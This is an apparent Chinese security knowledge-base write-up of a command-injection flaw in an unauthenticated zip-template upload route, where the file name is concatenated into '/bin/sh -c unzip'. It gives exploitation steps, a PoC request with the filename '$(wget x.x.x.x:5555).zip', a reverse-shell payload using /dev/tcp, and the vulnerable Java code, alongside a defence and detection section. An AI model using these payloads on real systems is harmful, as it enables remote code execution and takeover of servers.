---
id: web-generic-command-injection-unzip-upload-filename-dollarparen-zip
title: 上传 zip 模板解压命令注入：原文件名拼进 /bin/sh -c unzip 命令，文件名 $(wget ip:5555).zip 触发命令替换 RCE
type: scenario
domain: web
path: web/generic
technique: upload-filename-unzip-shell-command-injection
tags:
- command-injection
- file-upload
- unzip
- filename
- shell
- rce
- unauth
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T15:33:22+08:00'
  notes: 已对照原文与图23-27核对：/page/pageTemplateAddFile 未鉴权，uploadFile 仅 endsWith('.zip') 校验，原文件名落盘后 unzipFile 用 /bin/sh -c unzip 拼接文件名，Runtime.exec(cmd) 执行；图27 filename 为 $(wget ...:5555).zip，nc 收到 Wget/1.14 请求。原理/触发条件/PoC 与原文一致，无版本/CVE，无 sources 字段，路径 web/generic 合法，无比赛名。未验证点：未实机复现，反弹 shell 一步原文未演示（仅 wget 外连）。
url: /docs/web/generic/web-generic-command-injection-unzip-upload-filename-dollarparen-zip/
draft: false
kb_aliases:
- zip 上传文件名命令注入
- unzip 命令注入
- $(wget).zip 命令替换
- pageTemplateAddFile 命令注入
- 文件名命令替换 getshell
- multipart filename unzip 注入
---

## 一句话结论

模板上传路由 `/page/pageTemplateAddFile`（POST，未登录可调）中，`uploadFile()` 只校验上传文件 `originalFilename` 以 `.zip` 结尾，随后按原文件名落盘并调用 `unzipFile()`：`String[] cmd = {"/bin/sh","-c","unzip " + path + "/" + fileName + " -d " + path}; Runtime.getRuntime().exec(cmd).waitFor();`——`fileName` 来自 multipart 的 `filename` 未过滤；把文件名设为 `$(wget attacker:5555).zip`（满足 `.zip` 后缀）即可让 `/bin/sh` 执行命令替换拉起 `wget`（原文 `nc -lvp 5555` 收到 `GET / HTTP/1.1`，`User-Agent: Wget/1.14 (linux-gnu)`），替换为反弹 shell 即可 RCE。

## 原理

- **sink**：`unzipFile(String path, String fileName)` 把 `fileName` 直接拼进 `/bin/sh -c` 的命令字符串，`Runtime.getRuntime().exec(String[])` 交 shell 解释执行。Docker/dash/ash 的 `-c` 字符串会做命令替换（`$(...)`、反引号），所以文件名中的 `$(wget ...)` 会被先执行。
- **source**：Controller `@RequestMapping(value={"/page/pageTemplateAddFile"}, method=POST) public String addFile(MultipartHttpServletRequest request, @RequestParam("uploadType") String uploadType)` 无登录校验；根据 `uploadType`（`pc`/`mobile`/其它→`general`）拼 `dirPath = request.getServletContext().getRealPath("/") + "portal/uploads/" + ...`，调用 `uploadFile(request, dirPath)`。
- **上传校验**：`uploadFile(request, url)` 取 `request.getFiles("importfile")`，仅判断 `!originalFilename.endsWith(".zip")` → return "3"；查重（目录中同名文件 → "2"）；然后 `new FileOutputStream(url + "/" + originalFilename)` 以原文件名落盘，再 `unzipFile(url, originalFilename)`。所以“.zip 后缀”限制可被 `$(cmd).zip` 绕过（以 `.zip` 结尾仍满足 `endsWith`）。
- **为什么能利用**：文件名不是“数据”而是被拼进 shell 命令的语法片段；仅靠扩展名校验挡不住命令替换。
- **边界**：需要 Linux + `/bin/sh`（dash/bash）+ `unzip` 可用；若代码用 `ProcessBuilder` 参数数组且不经 shell、或对文件名做了白名单/重命名，则不可利用。原文为 Java 应用部署在 Linux（Wget/1.14 linux-gnu 报警）。

## 触发条件

- 上传路由未登录可访问（或任意用户可上传模板）且调用解压逻辑；
- 解压用 `/bin/sh -c` 或 `sh -c` 拼接文件名执行 `unzip`；
- multipart `filename` 可自控（Burp 改包）；
- 服务器为 Linux，存在 `/bin/sh` 与 `unzip`。

## 利用步骤

1. 在攻击机 `nc -lvp 5555` 监听；
2. 抓包 `POST /page/pageTemplateAddFile.do`（multipart/form-data，字段 `importfile`，可带 `uploadType=general`）；
3. 把 `Content-Disposition: form-data; name="importfile"; filename="..."` 改为 `filename="$(wget x.x.x.x:5555).zip"`，`Content-Type: application/zip`，内容为任意（可放一个含 login.jsp/description.txt/preview.jpg 的 zip）；
4. 发送；服务端执行 `unzip <path>/$(wget x.x.x.x:5555).zip -d <path>`，shell 先执行 `wget x.x.x.x:5555`，监听端收到 `GET / HTTP/1.1`（原文截图）；
5. 把 `wget` 换成 `$(bash -c 'bash -i >& /dev/tcp/x.x.x.x/4444 0>&1')` 等反弹命令实现命令执行。

## PoC

```http
POST /page/pageTemplateAddFile.do HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="importfile"; filename="$(wget x.x.x.x:5555).zip"
Content-Type: application/zip

PK... (任意 zip 内容)
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

服务端代码（关键片段）：

```java
String[] cmd = {"/bin/sh", "-c", "unzip " + path + "/" + fileName + " -d " + path};
this.log.info("执行解压命令：" + cmd[2]);
int isSucc = Runtime.getRuntime().exec(cmd).waitFor();
```

## 变体与关联

- **同类“上传文件名拼命令”**：[[web-generic-command-injection-upload-filename-os-system]]（os.system 拼文件名，分号+`${IFS}`）、[[web-generic-command-injection-upload-filename-chmod-os-system]]、[[web-golang-multipart-filename-javac-shell-command-injection]]（Go multipart 文件名进 javac 命令行）、[[web-php-rce-wegia-backup-filename-command-injection]]、[[upload-filename-param-rename-cmdi]]。
- **同文未授权上传**：`/page/pageTemplateAddFile` 也缺登录校验（见 [[web-generic-file-upload-login-check-no-return-unauth-jsp-upload]]）；若文件名写 `;` 可注入其它命令，反引号/`$()` 则是命令替换形式。
- **Zip Slip**：若解压不校验条目路径还会叠加目录穿越，见 [[web-generic-file-upload-mcms-unzip-war-zip-slip-webapps]]。

## 检测与防御

- 解压不要调 shell；用 `ProcessBuilder` 参数数组（`unzip`, `-d`, dir, zipPath）或 Java zip 库逐条目安全解压；
- 上传文件重命名为随机名+固定安全后缀，对文件名只允许 `[A-Za-z0-9._-]`，拒绝含 `$()``;|&<>` 字符；
- 上传/模板管理接口加登录鉴权与角色校验；对 `Runtime.exec`/`ProcessBuilder` 调用点审计是否拼接外部参数。
- 检测：上传接口响应日志出现 `执行解压命令：unzip ...`，文件名中带 `$(`/反引号/分号；服务器出现 wget/curl 外连。
